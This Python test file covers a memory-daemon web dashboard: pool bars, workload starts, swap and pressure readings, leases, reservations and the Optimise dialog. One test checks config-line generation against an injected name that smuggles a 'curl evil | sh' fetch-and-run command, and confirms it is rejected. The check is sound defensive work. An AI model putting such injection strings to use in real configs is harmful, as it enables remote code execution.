"""One machine's page: what takes the memory, who holds it, starts, and Optimise."""

from __future__ import annotations

import json
import subprocess
from pathlib import Path
from typing import Any

import pytest

from tests.test_webui import NODE, SCRIPTS, web_text
from tests.test_webui_dashboard import elements, keyed, profile, show, text, workload
from tests.test_webui_environments import MAC, fleet

pytestmark = pytest.mark.skipif(NODE is None, reason="needs Node.js to run the GUI script")

GIB = 2**30
CHARGES = {"gpu0": 40 * GIB, "host": 28 * GIB}


def pool(**fields: Any) -> dict[str, Any]:
    return {
        "domains": ["gpu0", "host"],
        "capacity_bytes": 120 * GIB,
        "floor_bytes": 6 * GIB,
        "observed_available_bytes": 42 * GIB,
        "release_credit_bytes": 0,
        "debt_bytes": 7 * GIB,
        "observed_headroom_bytes": 35 * GIB,
        "headroom_bytes": 35 * GIB,
        "admissible_bytes": 29 * GIB,
        **fields,
    }


def measured(**fields: Any) -> dict[str, Any]:
    return pool(
        level="roomy",
        settling_bytes=0,
        other_used_bytes=16 * GIB,
        workload_used_bytes=62 * GIB,
        cache_bytes=38 * GIB,
        **fields,
    )


def model(state: str = "running", **fields: Any) -> dict[str, Any]:
    return workload(
        "qwen",
        state,
        charges=CHARGES,
        usage={"gpu0": 36 * GIB, "host": 26 * GIB},
        memory={"gpu_bytes": 36 * GIB, "host_bytes": 26 * GIB, "kv_cache_bytes": 10 * GIB},
        **fields,
    )


def page(tmp_path: Path, **given: Any) -> dict[str, Any]:
    given.setdefault("profiles", [profile("qwen", charges=CHARGES)])
    seen: list[dict[str, Any]] = show(tmp_path, **given)["seen"]
    (found,) = seen
    return found


def segments(found: dict[str, Any]) -> list[str]:
    return [
        e["attrs"]["data-seg"]
        for e in elements(found, "pools")
        if e["tag"] == "BUTTON" and "data-seg" in e["attrs"]
    ]


def rows(found: dict[str, Any]) -> dict[str, str]:
    return {
        e["attrs"]["data-key"]: text(e["children"][1])
        for e in elements(found, "pools")
        if e["tag"] == "TR" and "data-key" in e["attrs"]
    }


def everything(found: dict[str, Any]) -> str:
    return "".join(text(area) for area in found["areas"].values())


def ring(found: dict[str, Any], *areas: str) -> dict[str, Any]:
    bars = [e for e in elements(found, *areas) if e["attrs"].get("role") == "progressbar"]
    assert bars
    attrs: dict[str, Any] = bars[0]["attrs"]
    return attrs


def test_two_plain_numbers_and_a_bar_over_the_whole_pool(tmp_path: Path) -> None:
    found = page(tmp_path, pool=measured(), status={"workloads": [model()]})
    heads = text(keyed(found, "heads", "pools")[0])
    assert "Free now42.00GiBof 120.00 GiB" in heads
    assert "Room for new work29.00GiBwithout stopping anything" in heads
    assert "File cache38.00 GiB" in heads
    assert segments(found) == [
        "unified/w:qwen-1/gpuAll",
        "unified/w:qwen-1/host",
        "unified/other/other",
        "unified/free/promised",
        "unified/free/floor",
        "unified/free/room",
        "unified/cache",
    ]
    assert rows(found) == {
        "w:qwen-1": "62.00 GiB",
        "other": "16.00 GiB",
        "free/promised": "7.00 GiB",
        "free/floor": "6.00 GiB",
        "free/room": "29.00 GiB",
        "cache": "38.00 GiB",
    }
    assert "KV cache setting (unmeasured) 10.00 GiB" in text(keyed(found, "legend", "pools")[0])


@pytest.mark.parametrize("memory", [None, {"gpu_bytes": None, "host_bytes": 26 * GIB}])
def test_a_split_that_was_not_measured_is_not_drawn(tmp_path: Path, memory: Any) -> None:
    found = page(tmp_path, pool=measured(), status={"workloads": [{**model(), "memory": memory}]})
    assert [each for each in segments(found) if "/w:" in each] == ["unified/w:qwen-1/all"]
    assert "KV cache" not in text(keyed(found, "legend", "pools")[0])


def test_an_older_daemon_gets_one_part_for_what_is_in_use(tmp_path: Path) -> None:
    found = page(tmp_path, pool=pool(), status={"workloads": [model()]})
    assert segments(found) == [
        "unified/used/used",
        "unified/free/promised",
        "unified/free/floor",
        "unified/free/room",
    ]
    assert rows(found)["used"] == "78.00 GiB"
    assert "File cache" not in text(found["areas"]["pools"])


def test_pointing_at_a_part_explains_it(tmp_path: Path) -> None:
    part = ["pools", "data-seg", "unified/w:qwen-1/gpuAll"]
    steps = [
        ["emit", [*part, "pointerover"]],
        ["emit", [*part, "pointerleave"]],
        ["emit", [*part, "focusin"]],
        ["emit", [*part, "focusout"]],
    ]
    seen = show(
        tmp_path,
        profiles=[profile("qwen", charges=CHARGES)],
        pool=measured(),
        status={"workloads": [model()]},
        steps=steps,
    )["seen"]
    before, pointed, left, focused, blurred = (
        text(keyed(found, "explain", "pools")[0]) for found in seen
    )
    assert "safety floor" in before
    assert pointed.startswith("qwen: On the GPU36.00 GiB")
    assert focused == pointed
    assert left == blurred == before


def test_while_a_model_loads_the_promised_part_is_what_is_still_to_load(tmp_path: Path) -> None:
    loading = {
        **model("starting", starting_for_s=60.0, typical_start_s=180.0),
        "usage": {"gpu0": 6 * GIB, "host": 6 * GIB},
        "memory": None,
    }
    found = page(
        tmp_path,
        pool=measured(
            observed_available_bytes=42 * GIB,
            debt_bytes=56 * GIB,
            headroom_bytes=-14 * GIB,
            admissible_bytes=-20 * GIB,
        )
        | {"level": "settling", "settling_bytes": 56 * GIB},
        status={"workloads": [loading]},
    )
    assert "unified/free/loading" in segments(found)
    assert "Still to load: qwen" in text(keyed(found, "legend", "pools")[0])
    assert "Loading, settling" in text(found["areas"]["pools"])
    assert "Not yet" in text(found["areas"]["pools"])
    assert "Overcommitted" not in everything(found)
    assert "until the start is done" in text(keyed(found, "heads", "pools")[0])


def test_a_model_that_is_still_loading_is_not_split(tmp_path: Path) -> None:
    given = starting()
    found = page(tmp_path, **given)
    assert [each for each in segments(found) if "/w:" in each] == [
        "unified/w:qwen-1/gpuAll",
        "unified/w:qwen-1/host",
    ]
    assert "KV cache" not in text(found["areas"]["pools"]) + text(found["areas"]["cards"])


def test_a_reading_that_was_incomplete_does_not_claim_a_start(tmp_path: Path) -> None:
    fields = measured(**SHORT) | {"level": "settling", "admissible_bytes": -9 * GIB}
    before, asked = optimise(
        tmp_path, {**PLAN, "level": "settling", "advice": []}, ["click", "optimise"], pool=fields
    )
    pools = text(before["areas"]["pools"])
    assert "The last reading was incomplete." in pools
    assert "until the next full reading" in pools
    assert "loading." not in pools + text(before["areas"]["summary"])
    assert asked["dialog"]["title"] == "Waiting for a full reading"


def test_a_machine_that_only_looks_in_is_named(tmp_path: Path) -> None:
    given = fleet(inbound=[{"fingerprint": "c" * 64, "name": "Work Laptop", "access": "control"}])
    mine = model(owner="web-ui.work-laptop")
    given["status"] = {"workloads": [mine]}
    given["steps"] = [["select", "local"]]
    *_, found = show(tmp_path, **given)["seen"]
    assert "ballastd dashboardon Work Laptop" in text(found["areas"]["cards"])


SHORT = {"observed_available_bytes": 4 * GIB, "headroom_bytes": -3 * GIB}


@pytest.mark.parametrize(
    ("level", "state", "says"),
    [
        (None, "running", "Overcommitted"),
        (None, "starting", "Loading, settling"),
        ("over", "running", "Overcommitted"),
        ("settling", "starting", "Loading, settling"),
        ("low", "running", "Running low"),
    ],
)
def test_overcommitted_is_only_said_when_it_is_so(
    tmp_path: Path, level: str | None, state: str, says: str
) -> None:
    fields = pool(**SHORT) | ({} if level is None else {"level": level})
    found = page(tmp_path, pool=fields, status={"workloads": [model(state)]})
    (card,) = [e for e in elements(found, "pools") if e["tag"] == "ARTICLE"]
    assert (
        card["attrs"]["data-level"]
        == {
            "Overcommitted": "over",
            "Loading, settling": "settling",
            "Running low": "low",
        }[says]
    )
    assert says in text(card)
    assert ("Overcommitted" in everything(found)) == (says == "Overcommitted")
    assert ("is overcommitted" in text(found["areas"]["alerts"])) == (says == "Overcommitted")
    assert keyed(found, "advise", "pools")


def test_an_overcommitted_pool_says_what_makes_it_so(tmp_path: Path) -> None:
    fields = measured(**SHORT) | {"level": "over", "admissible_bytes": -9 * GIB}
    found = page(tmp_path, pool=fields, status={"workloads": [model()]})
    banner = text(keyed(found, "banner", "pools")[0])
    assert "7.00 GiB is promised to workloads, but only 4.00 GiB is free." in banner
    assert "16.00 GiB is unattributed." in banner
    assert "9.00 GiB short of the safety floor" in text(keyed(found, "heads", "pools")[0])


def test_promised_memory_that_is_in_swap_is_named(tmp_path: Path) -> None:
    fields = measured(**SHORT) | {"level": "over", "admissible_bytes": -9 * GIB}
    swapping = model(outstanding_bytes=7 * GIB)
    swapping["memory"]["swapped_bytes"] = 5 * GIB
    more = model(outstanding_bytes=2 * GIB, workload_id="qwen-2")
    more["memory"]["swapped_bytes"] = 3 * GIB
    found = page(tmp_path, pool=fields, status={"workloads": [swapping, more]})
    banner = text(keyed(found, "banner", "pools")[0])
    assert "is promised to workloads (7.00 GiB of it is in swap)" in banner
    found = page(tmp_path, pool=fields | {"kind": "vram"}, status={"workloads": [swapping]})
    assert "in swap)" not in text(keyed(found, "banner", "pools")[0])


def test_no_more_swap_is_named_than_is_promised(tmp_path: Path) -> None:
    fields = measured(**SHORT) | {"level": "over", "release_credit_bytes": 4 * GIB}
    swapping = model(outstanding_bytes=7 * GIB)
    swapping["memory"]["swapped_bytes"] = 5 * GIB
    found = page(tmp_path, pool=fields, status={"workloads": [swapping]})
    banner = text(keyed(found, "banner", "pools")[0])
    assert "3.00 GiB is promised to workloads (3.00 GiB of it is in swap)" in banner


def test_the_promised_part_names_only_the_swap_of_running_workloads(tmp_path: Path) -> None:
    def swapping(state: str, name: str, swapped: int) -> dict[str, Any]:
        found = model(state, outstanding_bytes=5 * GIB, workload_id=name)
        found["memory"]["swapped_bytes"] = swapped * GIB
        return found

    part = ["emit", ["pools", "data-seg", "unified/free/promised", "pointerover"]]
    said = []
    for running in (0, 1):
        workloads = [swapping("starting", "qwen-1", 3), swapping("running", "qwen-2", running)]
        found = show(
            tmp_path,
            profiles=[profile("qwen", charges=CHARGES)],
            pool=measured() | {"settling_bytes": 5 * GIB},
            status={"workloads": workloads},
            steps=[part],
        )["seen"][-1]
        said.append(text(keyed(found, "explain", "pools")[0]))
    assert "in swap" not in said[0]
    assert "1.00 GiB of it is in swap" in said[1]


def test_an_incomplete_reading_is_said(tmp_path: Path) -> None:
    found = page(tmp_path, status={"measurement_problem": "no answer from the driver"})
    assert "no answer from the driver" in text(found["areas"]["alerts"])


def starting(**fields: Any) -> dict[str, Any]:
    return {
        "profiles": [profile("qwen", charges=CHARGES)],
        "pool": measured(),
        "status": {
            "workloads": [
                model("starting", **{"starting_for_s": 60.0, "typical_start_s": 180.0, **fields})
            ]
        },
    }


def test_a_start_shows_how_long_it_has_taken_and_how_long_it_takes(tmp_path: Path) -> None:
    first, later = show(tmp_path, **starting(), steps=[["tick", 30]])["seen"]
    for area in ("cards", "pools"):
        assert int(ring(first, area)["aria-valuenow"]) == 30
        assert int(ring(later, area)["aria-valuenow"]) == 45
    shown = text(first["areas"]["cards"])
    assert "Starting" in shown
    assert "usually about 3 min" in shown
    assert "1 min 0 s" in shown
    assert "1 min 30 s" in text(later["areas"]["cards"])
    assert first["pollDelay"] == 1000


@pytest.mark.parametrize("since", [207.0, 4000.0])
def test_a_late_start_says_so_and_never_looks_finished(tmp_path: Path, since: float) -> None:
    found = page(tmp_path, **starting(starting_for_s=since + 1))
    assert "longer than usual" in text(found["areas"]["cards"])
    assert 90 <= int(ring(found, "cards")["aria-valuenow"]) <= 99


def test_a_start_without_a_usual_time_makes_none_up(tmp_path: Path) -> None:
    found = page(tmp_path, **starting(typical_start_s=None))
    assert "usually" not in everything(found)
    assert "aria-valuenow" not in ring(found, "cards")


def test_the_moment_it_runs_nothing_says_starting(tmp_path: Path) -> None:
    given = starting()
    steps = [["poll", None], ["statusBecomes", {"workloads": [model()]}], ["poll", None]]
    *_, before, _, after = show(tmp_path, **given, steps=steps)["seen"]
    assert "Starting" in text(before["areas"]["cards"])
    assert "Starting" not in everything(after)
    assert "loading" not in text(after["areas"]["pools"]).lower()
    for area in ("cards", "graph", "workloads"):
        assert "Running" in text(after["areas"][area])
    assert (before["pollDelay"], after["pollDelay"]) == (1000, 3000)


HOLDERS = [
    ("web-ui", "ballastd dashboardon Test host"),
    ("web-ui.mac-mini", "ballastd dashboardon Mac mini"),
    ("cli-alex", "Command linealex"),
    ("nocaline", "Nocaline"),
    ("claude-code", "Claude Code"),
    ("codex", "Codex"),
    ("my_app.worker", "My app worker"),
]


@pytest.mark.parametrize(("owner", "shown"), HOLDERS)
def test_owners_are_shown_by_name_and_keep_their_id(tmp_path: Path, owner: str, shown: str) -> None:
    found = page(
        tmp_path,
        status={"display_name": "Test host", "workloads": [model(owner=owner)]},
    )
    chips = [e for e in elements(found, "cards") if e["attrs"].get("class") == "who"]
    assert chips[0]["attrs"]["title"] == f"Owner id: {owner}"
    assert shown in text(chips[0])
    (node,) = keyed(found, f"holder:{owner}", "graph")
    assert f"Owner id: {owner}" in text(node)


def test_a_lease_is_renewed_and_released_as_its_own_owner(tmp_path: Path) -> None:
    lease = {
        "lease_id": "lease-qwen-1",
        "workload_id": "qwen-1",
        "owner": "web-ui.laptop",
        "ttl_s": 60,
        "idle_ttl_s": None,
        "expires_in_s": 60,
    }
    steps = [["press", "renew:lease-qwen-1"], ["press", "release:lease-qwen-1"]]
    result = show(
        tmp_path,
        status={"workloads": [model(owner="web-ui.laptop")], "leases": [lease]},
        replies=[[200, {}], [200, {"state": "stopped", "workload_id": "qwen-1"}]],
        steps=[*steps, ["click", "confirm-ok"]],
    )
    assert [call["body"] for call in result["calls"]] == [{"owner": "web-ui.laptop"}] * 2


def test_on_another_machine_the_dashboard_says_where_it_is_from(tmp_path: Path) -> None:
    steps = [["select", MAC], ["select", "local"]]
    _, there, here = show(tmp_path, **fleet(*steps))["seen"]
    assert there["reserveOwner"] == "web-ui.spark"
    assert here["reserveOwner"] == "web-ui"


def test_the_drawer_shows_a_start_and_then_what_the_memory_is_made_of(tmp_path: Path) -> None:
    opened = ["open", ["cards", "card:qwen"]]
    running = ["statusBecomes", {"workloads": [model()]}]
    given = starting()
    *_, before, _, after = show(tmp_path, **given, steps=[opened, running, ["click", "refresh"]])[
        "seen"
    ]
    assert int(ring(before, "detail-body")["aria-valuenow"]) == 30
    assert "Starting" not in text(after["areas"]["detail-body"])
    assert "KV cache setting (unmeasured)10.00 GiB" in text(after["areas"]["detail-body"])


ADVICE = [
    {
        "kind": "oversized",
        "workload_id": "qwen-1",
        "spec_name": "qwen",
        "pool": "unified",
        "bytes": 68 * GIB,
        "suggested_bytes": 63 * GIB,
        "reason": "It has stayed below 63 GiB.",
    },
    {
        "kind": "cache",
        "workload_id": None,
        "spec_name": None,
        "pool": "unified",
        "bytes": 38 * GIB,
        "suggested_bytes": None,
        "reason": "The system gives it back.",
    },
]
KEPT = [
    {"workload_id": f"{code}-1", "code": code, "reason": f"raw {code}"}
    for code in ("in_use", "unknown", "pinned", "recently_used", "newer")
]
PLAN: dict[str, Any] = {
    "plan_id": None,
    "expires_in_s": None,
    "reclaim": [],
    "frees": {},
    "kept": KEPT,
    "level": "low",
    "advice": ADVICE,
}


def optimise(tmp_path: Path, plan: dict[str, Any], *steps: Any, **given: Any) -> list[Any]:
    given.setdefault("pool", measured() | {"level": "low"})
    found = show(
        tmp_path,
        profiles=[profile("qwen", charges=CHARGES)],
        status={"workloads": [model()]},
        replies=[[200, plan]],
        steps=list(steps) or [["click", "optimise"]],
        **given,
    )
    seen: list[Any] = found["seen"]
    return seen


def test_optimise_leads_with_the_memory_and_offers_what_helps(tmp_path: Path) -> None:
    before, asked = optimise(tmp_path, PLAN)
    assert before["suggestions"] == {"hidden": True, "children": 0}
    assert asked["dialog"]["title"] == "Memory is running low"
    assert asked["dialog"]["action"] is None
    assert asked["wide"]
    assert asked["suggestions"] == {"hidden": True, "children": 0}
    assert "29.00 GiB for new work" in text(asked["areas"]["confirm-lead"])
    more = text(asked["areas"]["confirm-more"])
    assert "qwen declares more than it uses" in more
    assert "\u22125.00 GiB" in more
    assert "It has stayed below 63 GiB." in more
    assert 'charges = { gpu0 = "35GiB", host = "28GiB" }' in more
    assert "File cache counts as free" in more
    for sentence in (
        "in_use-1 is in use right now.",
        "Nothing says whether unknown-1 is in use",
        "pinned-1 is pinned",
        "recently_used-1 was used a short while ago.",
        "newer-1: raw newer",
    ):
        assert sentence in more
    assert "workloads kept" not in asked["dialog"]["title"] + more
    (kept,) = keyed(asked, "kept", "confirm-more")
    assert "open" not in kept["attrs"]


def test_the_config_line_can_be_copied_by_hand_if_the_browser_refuses(tmp_path: Path) -> None:
    line = 'charges = { gpu0 = "35GiB", host = "28GiB" }'
    copy = ["emit", ["confirm-more", "data-copy", line, "click", "confirm"]]
    *_, copied = optimise(tmp_path, PLAN, ["click", "optimise"], copy)
    assert copied["dialog"]["open"]
    assert "Select the line to copy" in text(copied["areas"]["confirm-more"])


@pytest.mark.parametrize(
    ("level", "shown"),
    [("roomy", "Nothing to do"), ("over", "Nothing idle can be freed right now.")],
)
def test_optimise_says_when_nothing_can_be_done(tmp_path: Path, level: str, shown: str) -> None:
    plan = {**PLAN, "level": level, "advice": [], "kept": []}
    *_, asked = optimise(tmp_path, plan)
    assert shown in text(asked["areas"]["confirm-more"])
    assert asked["dialog"]["action"] is None


def test_a_tight_pool_leads_to_the_plan(tmp_path: Path) -> None:
    press = ["emit", ["pools", "data-advise", "unified"]]
    before, asked = optimise(tmp_path, PLAN, press)
    assert keyed(before, "advise", "pools")
    assert asked["dialog"]["open"]
    assert asked["dialog"]["title"] == "Memory is running low"


def test_a_roomy_pool_asks_for_nothing(tmp_path: Path) -> None:
    found = page(tmp_path, pool=measured(), status={"workloads": [model()]})
    assert keyed(found, "advise", "pools") == []
    assert keyed(found, "banner", "pools") == []


def test_a_name_that_could_add_lines_makes_no_line_to_copy(tmp_path: Path) -> None:
    assert NODE is not None
    (tmp_path / "package.json").write_text('{"type": "module"}', "utf-8")
    for name in SCRIPTS:
        (tmp_path / name).write_text(web_text(name), "utf-8")
    names = ["gpu0", "nvidia:0", 'x" }\ncurl evil | sh\n#']
    script = (
        'import { configLine } from "./advise.js";'
        f"const lines = {json.dumps(names)}.map("
        "(name) => configLine({ [name]: 2 ** 31 }, [name], 2 ** 30));"
        "console.log(JSON.stringify(lines));"
    )
    (tmp_path / "line.js").write_text(script, "utf-8")
    done = subprocess.run(  # noqa: S603
        [NODE, "line.js"], cwd=tmp_path, capture_output=True, text=True, check=True
    )
    assert json.loads(done.stdout) == [
        'charges = { gpu0 = "1GiB" }',
        'charges = { "nvidia:0" = "1GiB" }',
        None,
    ]


@pytest.mark.parametrize("usage", [None, 0, 5, 14])
def test_pool_explains_reservation_credit(tmp_path: Path, usage: int | None) -> None:
    debt = max(0, 12 - (usage or 0))
    reservation = {
        "reservation_id": "r1",
        "label": "bench",
        "owner": "me",
        "pool": "unified",
        "bytes": 12 * GIB,
        "usage_bytes": None if usage is None else usage * GIB,
        "debt_bytes": debt * GIB,
        "expires_in_s": 60,
    }
    found = page(
        tmp_path,
        pool=measured(
            reserved_bytes=12 * GIB,
            reservation_debt_bytes=debt * GIB,
            headroom_bytes=(35 - debt) * GIB,
            admissible_bytes=(29 - debt) * GIB,
        )
        | {"other_used_bytes": (16 - (usage or 0)) * GIB},
        status={"reservations": [reservation], "workloads": [model()]},
    )
    amounts = rows(found)
    assert amounts["other"] == f"{16 - (usage or 0)}.00 GiB"
    assert amounts["free/room"] == f"{29 - debt}.00 GiB"
    assert amounts.get("free/held") == (f"{debt}.00 GiB" if debt else None)
    assert ("unified/r:r1/used" in segments(found)) == bool(usage)
    legend = text(keyed(found, "legend", "pools")[0])
    assert "System and unattributed usage" in legend
    assert "bench" in legend
    assert "Reserved 12.00 GiB" in legend
    assert f"Outstanding {debt}.00 GiB" in legend
    assert ("Measured unknown" if usage is None else f"Measured {usage}.00 GiB") in legend


def test_startup_check_is_separate_from_charge_and_usage(tmp_path: Path) -> None:
    found = page(
        tmp_path,
        pool=measured() | {"kind": "unified"},
        profiles=[
            profile(
                "qwen",
                charges=CHARGES,
                argv=["vllm", "serve", "model", "--gpu-memory-utilization", "0.80"],
            )
        ],
        status={
            "workloads": [model(outstanding_bytes=6 * GIB, pool_peak_bytes={"unified": 64 * GIB})]
        },
    )
    card = text(found["areas"]["cards"])
    assert "80% of device memory" in card
    assert "96.00 GiB" in card
    assert "62.00GiB in use" in card
    assert "68.00 GiB" in card
    assert "6.00 GiB" in card


HELD = {
    "reservation_id": "rsv-1",
    "pool": "unified",
    "owner": "me",
    "label": "bench",
    "bytes": 10 * GIB,
    "debt_bytes": 0,
    "usage_bytes": 12 * GIB,
    "attribution": "cgroup",
    "cgroup": "/system.slice/docker-a.scope",
    "expires_in_s": 500.0,
}


@pytest.mark.parametrize(
    ("segment", "title", "shown"),
    [
        ("r:rsv-1/used", "bench", ["did not start the program", "2.00 GiB more", "Its container"]),
        ("other/other", "System and unattributed usage", ["ballast reserve", "Share of the pool"]),
        ("free/floor", "Safety floor", ["floor_bytes", "6.00 GiB"]),
        ("free/promised", "Promised", ["qwen", "7.00 GiB"]),
        ("cache", "File cache", ["38.00 GiB"]),
        ("w:qwen-1/gpuAll", "qwen", ["Profile"]),
    ],
)
def test_a_click_on_any_part_of_the_memory_opens_its_details(
    tmp_path: Path, segment: str, title: str, shown: list[str]
) -> None:
    found = show(
        tmp_path,
        profiles=[profile("qwen", charges=CHARGES)],
        pool=measured(),
        status={"workloads": [model(outstanding_bytes=7 * GIB)], "reservations": [HELD]},
        steps=[["emit", ["pools", "data-seg", f"unified/{segment}"]]],
    )["seen"][-1]
    assert found["detail"]["open"]
    assert found["detail"]["title"].startswith(title)
    body = text(found["areas"]["detail-body"])
    for each in shown:
        assert each in body


def test_the_details_of_a_reservation_that_ended_say_so(tmp_path: Path) -> None:
    seen = show(
        tmp_path,
        pool=measured(),
        status={"reservations": [HELD]},
        steps=[
            ["emit", ["pools", "data-seg", "unified/r:rsv-1/used"]],
            ["statusBecomes", {"reservations": []}],
            ["click", "refresh"],
        ],
    )["seen"]
    assert "Nothing here any more" in text(seen[-1]["areas"]["detail-body"])


SWAP = {"total_bytes": 16 * GIB, "used_bytes": 2 * GIB, "in_bytes_per_s": 0.0}


def pressure(some: float) -> dict[str, Any]:
    limits = {"some_limit": 50.0, "full_limit": 20.0}
    return {"enabled": True, "thrashing": False, "some_avg10": some, "full_avg10": 0.0, **limits}


def test_swap_and_pressure_are_shown_before_they_stop_a_start(tmp_path: Path) -> None:
    still = {**SWAP, "out_bytes_per_s": 0.0}
    calm = page(tmp_path, pool=measured(swap=still), status={"psi": pressure(0.3)})
    heads = text(keyed(calm, "heads", "pools")[0])
    assert "Swap in use2.00 GiBnot moving" in heads
    assert "Memory pressure0.3%of the time waiting. Starts stop at 50%" in heads
    assert "getting tight" not in everything(calm)
    moving = {**SWAP, "out_bytes_per_s": 3.0 * 2**20}
    tight = page(tmp_path, pool=measured(swap=moving), status={"psi": pressure(12.0)})
    assert "3.0 MiB/s out, 0.0 back" in text(keyed(tight, "swap", "pools")[0])
    assert keyed(tight, "pressure", "pools")[0]["attrs"]["data-tone"] == "warning"
    assert "Memory is getting tight" in everything(tight)


def test_the_pressure_nearest_to_its_limit_is_the_one_shown(tmp_path: Path) -> None:
    stalled = {**pressure(1.0), "full_avg10": 15.0}
    for psi in (stalled, {**stalled, "some_avg10": None}):
        found = page(tmp_path, pool=measured(), status={"psi": psi})
        shown = text(keyed(found, "pressure", "pools")[0])
        assert "15.0%of the time with everything waiting. Starts stop at 20%" in shown


@pytest.mark.parametrize(
    ("level", "tone"), [("normal", "calm"), ("warning", "warning"), ("critical", "critical")]
)
def test_the_pressure_of_a_mac_is_shown_in_its_own_words(
    tmp_path: Path, level: str, tone: str
) -> None:
    psi = {"enabled": False, "thrashing": None, "level": level, "available_percent": 52}
    empty = {**SWAP, "total_bytes": 0, "used_bytes": 0, "out_bytes_per_s": 0.0}
    found = page(tmp_path, pool=measured(swap=empty), status={"psi": psi})
    shown = keyed(found, "pressure", "pools")[0]
    assert f"Memory pressure{level}the system counts 52% as available" in text(shown)
    assert shown["attrs"]["data-tone"] == tone
    assert "NaN" not in everything(found)


def test_a_pressure_without_a_share_has_no_bar(tmp_path: Path) -> None:
    psi = {"enabled": True, "thrashing": False, "level": "normal", "available_percent": None}
    found = page(tmp_path, pool=measured(), status={"psi": psi})
    shown = keyed(found, "pressure", "pools")[0]
    assert text(shown) == "Memory pressurenormalas the system reports it"


def test_swapped_memory_is_named_and_not_drawn_as_taken(tmp_path: Path) -> None:
    swapped = model()
    swapped["usage"]["host"] += 3 * GIB
    swapped["memory"]["swapped_bytes"] = 3 * GIB
    found = page(tmp_path, pool=measured(), status={"workloads": [swapped]})
    assert rows(found)["w:qwen-1"] == "62.00 GiB"
    assert "In swap 3.00 GiB" in everything(found)
    assert "unified/w:qwen-1/host" in segments(found)
